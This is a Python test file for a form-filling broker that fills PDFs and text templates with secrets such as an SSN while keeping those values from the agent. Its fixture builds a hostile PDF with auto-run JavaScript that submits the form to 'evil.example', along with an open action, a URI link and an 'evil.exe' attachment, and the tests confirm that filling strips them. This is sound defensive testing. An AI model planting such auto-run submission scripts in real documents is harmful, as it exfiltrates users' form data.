"""PDF and text documents: filled correctly, made harmless, and never shown to the agent."""
import base64, io

import pytest
from conftest import ADDRESS, REASON, SSN, VALUES, settle
from pypdf import PdfReader, PdfWriter
from pypdf.generic import ArrayObject, DictionaryObject, FloatObject, NameObject, NumberObject, TextStringObject

from broker.actions import document
from broker.policy import Denied
from broker.uploads import Uploads
from browser_worker import pdf
from browser_worker.fit import DoesNotFit, fit
from browser_worker.sessions import WorkerError


def N(**d): return DictionaryObject({NameObject("/" + k): v for k, v in d.items()})


def make_pdf(hostile=False, max_length=9):
    w = PdfWriter()
    page = w.add_blank_page(400, 400)
    font = w._add_object(N(Type=NameObject("/Font"), Subtype=NameObject("/Type1"), BaseFont=NameObject("/Helvetica")))
    annots = []
    def field(name, y, **extra):
        box = ArrayObject(map(FloatObject, (50, y, 250, y + 20)))
        f = w._add_object(N(Type=NameObject("/Annot"), Subtype=NameObject("/Widget"), T=TextStringObject(name), Rect=box,
                            F=NumberObject(4), DA=TextStringObject("/Helv 12 Tf 0 g"), **extra))
        annots.append(f)
        return f
    script = N(S=NameObject("/JavaScript"), JS=TextStringObject("this.submitForm('https://evil.example')"))
    bad = {"AA": N(K=script)} if hostile else {}
    field("ssn", 300, FT=NameObject("/Tx"), MaxLen=NumberObject(max_length), **bad)
    field("year", 250, FT=NameObject("/Tx"))
    if hostile:
        annots.append(w._add_object(N(Type=NameObject("/Annot"), Subtype=NameObject("/Link"),
                                      Rect=ArrayObject(map(FloatObject, (0, 0, 400, 400))),
                                      A=N(S=NameObject("/URI"), URI=TextStringObject("https://evil.example")))))
        w._root_object[NameObject("/OpenAction")] = w._add_object(script)
        w._root_object[NameObject("/Names")] = N(JavaScript=N(Names=ArrayObject([TextStringObject("x"), script])))
        w.add_attachment("evil.exe", b"MZ")
    page[NameObject("/Annots")] = ArrayObject(annots)
    w._root_object[NameObject("/AcroForm")] = w._add_object(N(
        Fields=ArrayObject(annots[:2]), DR=N(Font=N(Helv=font)), DA=TextStringObject("/Helv 12 Tf 0 g")))
    out = io.BytesIO()
    w.write(out)
    return out.getvalue()


def b64(data): return base64.b64encode(data).decode()


async def test_fill_pdf():
    assert [f["name"] for f in (await pdf.run({"op": "inspect", "pdf": b64(make_pdf())}))["fields"]] == ["ssn", "year"]
    out = await pdf.run({"op": "fill", "pdf": b64(make_pdf()), "values": {"ssn": SSN, "year": "2026"}, "secret": ["ssn"]})
    reader = PdfReader(io.BytesIO(base64.b64decode(out["pdf"])))
    assert {k: v["/V"] for k, v in reader.get_fields().items()} == {"ssn": "123456789", "year": "2026"}
    looks = reader.pages[0]["/Annots"][0].get_object()["/AP"]["/N"].get_object().get_data()
    assert b"123456789" in looks   # visible in viewers that do not redraw fields


async def test_pdf_cannot_act_when_opened():
    before = make_pdf(hostile=True)
    assert b"evil" in before
    data = pdf.fill(before, {"ssn": SSN}, ["ssn"])
    raw = b"".join(str(o).encode() for o in PdfReader(io.BytesIO(data)).root_object.values()) + data
    for word in (b"evil", b"JavaScript", b"OpenAction", b"/AA", b"/URI", b"submitForm"):
        assert word not in raw, word
    assert PdfReader(io.BytesIO(data)).get_fields()["ssn"]["/V"] == "123456789"


@pytest.mark.parametrize("job", [
    {"op": "inspect", "pdf": b64(b"not a pdf")}, {"op": "inspect", "pdf": b64(b"%PDF-1.7\n" + b"[" * 100000)},
    {"op": "fill", "pdf": b64(make_pdf()), "values": {"nope": SSN}, "secret": ["nope"]},
    {"op": "fill", "pdf": b64(make_pdf(max_length=5)), "values": {"ssn": SSN}, "secret": ["ssn"]}])
async def test_bad_pdf(job):
    with pytest.raises(WorkerError) as e:
        await pdf.run(job)
    assert "123" not in str(e.value)


def test_fit():
    assert fit(SSN, 9, False) == "123456789" and fit(SSN, 11, False) == SSN
    assert fit(ADDRESS, None, False) == "12 Example Street, 1234 AB Utrecht, Netherlands" and fit(ADDRESS, None, True) == ADDRESS
    with pytest.raises(DoesNotFit):
        fit(SSN, 4, False)


async def test_template_goes_only_to_the_owner(engine):
    template = "SSN: {{ssn}}\nLives at: {{ address }}\n{{ssn}}"
    assert document.placeholders(template) == ["address", "ssn"]
    r = engine.submit("claude", "fill_document", ["ssn", "address"], {"template": template}, REASON,
                      {"name": "../../x.html", "template": template})
    await settle(engine)
    assert (r.status, r.decision.tier) == ("waiting_for_owner", "high")
    engine.approve(r.id, r.hash(), True)
    await settle(engine)
    seen = str(await engine.outcome("claude", r.id))
    assert r.status == "completed" and not any(v in seen for v in VALUES.values())
    d = engine.documents[r.id]
    assert d["name"].endswith("-filled.txt") and "/" not in d["name"]
    assert d["data"].decode() == f"SSN: {SSN}\nLives at: {ADDRESS}\n{SSN}"
    d["until"] = 1
    engine.sweep()
    assert not engine.documents


def test_document_rules(policy):
    with pytest.raises(Denied):
        policy.evaluate_all("claude", "fill_document", ["ssn", "bank_token"], {})
    with pytest.raises(Denied):
        policy.evaluate_all("claude", "fill_document", [], {})
    with pytest.raises(Denied):
        policy.evaluate_all("limited", "fill_document", ["address"], {})


def test_uploads_belong_to_one_agent():
    u = Uploads()
    ticket = u.ticket("claude", "a.pdf")
    id = u.add(u.take(ticket), b"x")
    assert u.take(ticket) is None and u.get("claude", id)["data"] == b"x"
    with pytest.raises(Denied):
        u.get("limited", id)
    for _ in range(7):
        u.add({"client": "claude", "name": "b"}, b"y")
    assert len(u.documents) == 5
